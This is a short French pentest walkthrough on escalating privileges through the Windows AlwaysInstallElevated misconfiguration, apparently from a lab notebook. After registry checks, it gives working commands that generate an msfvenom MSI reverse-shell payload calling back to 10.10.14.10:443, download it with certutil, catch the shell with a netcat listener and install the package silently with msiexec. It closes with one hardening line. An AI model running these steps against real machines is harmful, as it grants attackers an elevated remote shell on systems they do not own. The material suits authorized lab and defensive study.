---
description: >-
  Vérifier et exploiter une configuration AlwaysInstallElevated dans un lab
  Windows.
icon: box-open
---

# AlwaysInstallElevated - Élévation locale Windows

{% hint style="info" %}
`AlwaysInstallElevated` est une mauvaise configuration Windows permettant à un utilisateur non administrateur d'installer des packages MSI avec des privilèges élevés lorsque les clés registre côté machine et côté utilisateur sont activées.
{% endhint %}

## Repérage

La configuration est intéressante lorsque les deux clés suivantes valent `1`:

```powershell
reg query HKCU/Software/Policies/Microsoft/Windows/Installer /v AlwaysInstallElevated
reg query HKLM/Software/Policies/Microsoft/Windows/Installer /v AlwaysInstallElevated
```

<figure><img src="../../.gitbook/assets/image (2332).png" alt=""><figcaption></figcaption></figure>

## Création du package MSI

Dans un environnement de lab, un package MSI peut être généré avec `msfvenom` afin de valider l'impact de la configuration:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.10 LPORT=443 --platform windows -a x64 -f msi -o reverse.msi
```

## Transfert

```powershell
certutil.exe -f -urlcache -split http://10.10.14.10/reverse.msi reverse.msi
```

<figure><img src="../../.gitbook/assets/image (2333).png" alt=""><figcaption></figcaption></figure>

## Exécution

Lancer l'écoute avant l'installation:

```bash
rlwrap nc -nlvp 443
```

Installer ensuite le MSI silencieusement:

```powershell
msiexec /quiet /qn /i reverse.msi
```

<figure><img src="../../.gitbook/assets/image (2334).png" alt=""><figcaption></figcaption></figure>

## À retenir

* La vulnérabilité dépend de deux clés registre activées.
* L'installation MSI s'exécute avec des privilèges élevés.
* En durcissement, désactiver cette configuration et surveiller les installations MSI anormales.
